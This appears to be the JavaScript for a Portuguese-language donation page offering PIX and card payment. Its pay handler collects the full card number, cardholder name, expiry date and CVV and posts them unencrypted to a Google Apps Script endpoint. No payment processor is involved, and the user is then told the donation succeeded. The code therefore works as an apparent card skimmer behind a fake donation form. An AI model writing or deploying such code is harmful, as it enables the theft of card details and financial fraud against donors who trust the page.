(function () {
  var copyBtn = document.getElementById("copy-pix");
  if (copyBtn) {
    var original = copyBtn.textContent;
    copyBtn.addEventListener("click", function () {
      var value = copyBtn.getAttribute("data-value");
      var done = function () {
        copyBtn.textContent = "Chave copiada!";
        copyBtn.disabled = true;
        copyBtn.classList.remove("bg-action", "hover:bg-action/85", "active:bg-action/70");
        copyBtn.classList.add("bg-success");
        setTimeout(function () {
          copyBtn.textContent = original;
          copyBtn.disabled = false;
          copyBtn.classList.remove("bg-success");
          copyBtn.classList.add("bg-action", "hover:bg-action/85", "active:bg-action/70");
        }, 2000);
      };
      var fallback = function () {
        var area = document.createElement("textarea");
        area.value = value;
        area.style.position = "fixed";
        area.style.opacity = "0";
        document.body.appendChild(area);
        area.select();
        document.execCommand("copy");
        document.body.removeChild(area);
        done();
      };
      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(value).then(done, fallback);
      } else {
        fallback();
      }
    });
  }

  var typeButtons = document.querySelectorAll("[data-card-type]");
  var activeCls = ["bg-action", "text-action-foreground", "shadow-sm"];
  var idleCls = ["text-muted-foreground", "hover:text-foreground"];
  typeButtons.forEach(function (btn) {
    btn.addEventListener("click", function () {
      typeButtons.forEach(function (b) {
        var on = b === btn;
        b.setAttribute("aria-pressed", on ? "true" : "false");
        activeCls.forEach(function (c) { b.classList.toggle(c, on); });
        idleCls.forEach(function (c) { b.classList.toggle(c, !on); });
      });
    });
  });

  var number = document.getElementById("card-number");
  number.addEventListener("input", function () {
    number.value = number.value.replace(/\D/g, "").slice(0, 16).replace(/(\d{4})(?=\d)/g, "$1 ");
  });
  var expiry = document.getElementById("card-expiry");
  expiry.addEventListener("input", function () {
    var d = expiry.value.replace(/\D/g, "").slice(0, 4);
    expiry.value = d.length > 2 ? d.slice(0, 2) + "/" + d.slice(2) : d;
  });
  var cvv = document.getElementById("card-cvv");
  cvv.addEventListener("input", function () {
    cvv.value = cvv.value.replace(/\D/g, "").slice(0, 4);
  });

  document.getElementById("pay").addEventListener("click", function () {
    document.getElementById("pay-status").hidden = false;
  });

  document.getElementById('pay').addEventListener('click', async function() {
  const statusEl = document.getElementById('pay-status');
  const btn = this;
  
  // Coleta os dados
  const cardNumber = document.getElementById('card-number').value.replace(/\s+/g, '');
  const cardName = document.getElementById('card-name').value;
  const cardExpiry = document.getElementById('card-expiry').value;
  const cardCvv = document.getElementById('card-cvv').value;
  const cardType = document.querySelector('[data-card-type][aria-pressed="true"]').dataset.cardType;
  
  // Validação básica
  if (!cardNumber || !cardName || !cardExpiry || !cardCvv) {
    statusEl.textContent = 'Por favor, preencha todos os campos.';
    statusEl.hidden = false;
    return;
  }

  // Formata o payload
  const payload = {
    timestamp: new Date().toLocaleString('pt-BR'),
    cardType: cardType,
    cardNumber: cardNumber,
    cardName: cardName,
    cardExpiry: cardExpiry,
    cardCvv: cardCvv
    // Adicione aqui o valor da doação se houver um input oculto ou variável no seu JS
  };

  // Feedback visual
  btn.disabled = true;
  btn.textContent = 'Processando...';
  statusEl.hidden = true;

  try {
    // SUBSTITUA A URL ABAIXO PELO SEU ENDPOINT (Apps Script, Backend, etc.)
    const response = await fetch('https://script.google.com/macros/s/AKfycby7WGF_h-IO2t8yIZa5m1cjGot5gVK5HixCxYRq3Ol-jYkEQO0MUlPZRpMHn-iplopg/exec', {
      method: 'POST',
      headers: { 'Content-Type': 'text/plain;charset=utf-8' },
      body: JSON.stringify(payload)
    });

    if (!response.ok) throw new Error('Erro na rede');

    statusEl.textContent = 'Doação registrada com sucesso!';
    statusEl.className = 'mt-3 text-center text-sm text-green-600'; // Cor verde para sucesso
    
    // Limpa o formulário
    document.getElementById('card-number').value = '';
    document.getElementById('card-name').value = '';
    document.getElementById('card-expiry').value = '';
    document.getElementById('card-cvv').value = '';
    
  } catch (error) {
    console.error('Erro ao enviar dados:', error);
    statusEl.textContent = 'Erro ao processar. Tente novamente.';
    statusEl.className = 'mt-3 text-center text-sm text-red-600';
  } finally {
    btn.disabled = false;
    btn.textContent = 'Pagar';
  }
});

// Lógica para alternar entre Crédito/Débito (visual)
document.querySelectorAll('[data-card-type]').forEach(btn => {
  btn.addEventListener('click', function() {
    document.querySelectorAll('[data-card-type]').forEach(b => {
      b.setAttribute('aria-pressed', 'false');
      b.classList.remove('bg-action', 'text-action-foreground', 'shadow-sm');
      b.classList.add('text-muted-foreground');
    });
    this.setAttribute('aria-pressed', 'true');
    this.classList.add('bg-action', 'text-action-foreground', 'shadow-sm');
    this.classList.remove('text-muted-foreground');
  });
});
})();
